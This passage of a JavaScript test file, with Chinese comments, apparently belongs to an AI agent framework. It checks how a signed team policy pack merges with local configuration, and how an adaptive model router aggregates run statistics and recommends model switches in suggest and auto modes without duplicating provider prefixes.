  const merged = loadAndMergeTeamPolicyPack({
    pack: tightenPack,
    trustedSigners,
    localConfig: {
      reliability: { approval: { sessionFork: false } },
      sandbox: { defaultTier: "ssh" }
    }
  });
  assert.equal(merged.effectiveConfig.reliability.approval.sessionFork, true);
  assert.equal(merged.effectiveConfig.sandbox.defaultTier, "ssh");
});

test("AT-MOD-05 回归：adaptive-router 保留含斜杠模型 ID（Magpie/OpenRouter）的 provider 前缀且避免重复叠加", () => {
  const events = [
    ...Array.from({ length: 4 }, () => ({
      modelSlot: "worker",
      language: "typescript",
      taskKind: "bugfix",
      provider: "magpie",
      model: "bulong/GLM-5.3-Flash",
      success: false,
      toolCalls: 4,
      toolErrors: 3,
      retries: 1,
      latencyMs: 1800,
      costUsd: 0.03,
      tokens: 3500
    })),
    ...Array.from({ length: 4 }, () => ({
      modelSlot: "worker",
      language: "typescript",
      taskKind: "bugfix",
      provider: "magpie",
      model: "bulong/DeepSeek-V4.1-Flash",
      success: true,
      toolCalls: 4,
      toolErrors: 0,
      retries: 0,
      latencyMs: 400,
      costUsd: 0.008,
      tokens: 800
    })),
    // 已携带 provider/ 前缀的模型名不得重复拼接为 magpie/magpie/...
    {
      modelSlot: "worker",
      language: "typescript",
      taskKind: "bugfix",
      provider: "magpie",
      model: "magpie/bulong/DeepSeek-V4.1-Flash",
      success: true,
      toolCalls: 4,
      toolErrors: 0,
      retries: 0,
      latencyMs: 390,
      costUsd: 0.008,
      tokens: 790
    }
  ];

  const stats = aggregateExecutionStats(events);
  const bucket = stats.byDimension["worker::typescript::bugfix"];
  assert.ok(bucket);
  assert.deepEqual(Object.keys(bucket.byModel).sort(), [
    "magpie/bulong/DeepSeek-V4.1-Flash",
    "magpie/bulong/GLM-5.3-Flash"
  ]);
  assert.equal(bucket.byModel["magpie/bulong/DeepSeek-V4.1-Flash"].totalRuns, 5);

  const evalBenchSnapshot = {
    ok: true,
    summary: { score: 1 },
    models: {
      "magpie/bulong/GLM-5.3-Flash": { passRate: 0.5 },
      "magpie/bulong/DeepSeek-V4.1-Flash": { passRate: 0.98 }
    },
    candidates: [
      { provider: "openrouter", model: "anthropic/claude-sonnet-4", passRate: 0.99, sampleCount: 4, p95LatencyMs: 350, avgCostUsd: 0.005 }
    ]
  };

  // 字符串槽位 & 对象槽位均必须命中推荐并产出带 provider 前缀的合法模型引用
  for (const currentSlots of [
    { worker: "magpie/bulong/GLM-5.3-Flash" },
    { worker: { provider: "magpie", model: "bulong/GLM-5.3-Flash" } },
    { worker: { resolved: "magpie/bulong/GLM-5.3-Flash" } }
  ]) {
    const suggestRes = recommendModelRouting({
      stats,
      evalBenchSnapshot,
      currentSlots,
      mode: "suggest",
      minSamples: 3
    });
    assert.equal(suggestRes.applied, false);
    assert.equal(suggestRes.requiresConfirmation, true);
    assert.equal(suggestRes.recommendations.length, 1);
    assert.equal(suggestRes.recommendations[0].currentModel, "magpie/bulong/GLM-5.3-Flash");
    assert.equal(suggestRes.recommendations[0].recommendedModel, "magpie/bulong/DeepSeek-V4.1-Flash");
    assert.equal(suggestRes.resolvedSlots.worker, "magpie/bulong/GLM-5.3-Flash");

    const autoRes = recommendModelRouting({
      stats,
      evalBenchSnapshot,
      currentSlots,
      mode: "auto",
      minSamples: 3
    });
    assert.equal(autoRes.applied, true);
    assert.equal(autoRes.requiresConfirmation, false);
    assert.equal(autoRes.recommendations.length, 1);
    assert.equal(autoRes.resolvedSlots.worker, "magpie/bulong/DeepSeek-V4.1-Flash");
  }

  // 验证 candidates 对象含斜杠模型（openrouter + anthropic/claude-sonnet-4）正常命中 prior
  const withOpenRouter = recommendModelRouting({
    stats,
    evalBenchSnapshot,
    currentSlots: { worker: "magpie/bulong/GLM-5.3-Flash" },
    candidates: [{ provider: "openrouter", model: "anthropic/claude-sonnet-4" }],
    mode: "auto",
    minSamples: 3
  });
  assert.equal(withOpenRouter.applied, true);
  assert.equal(withOpenRouter.resolvedSlots.worker, "openrouter/anthropic/claude-sonnet-4");
});

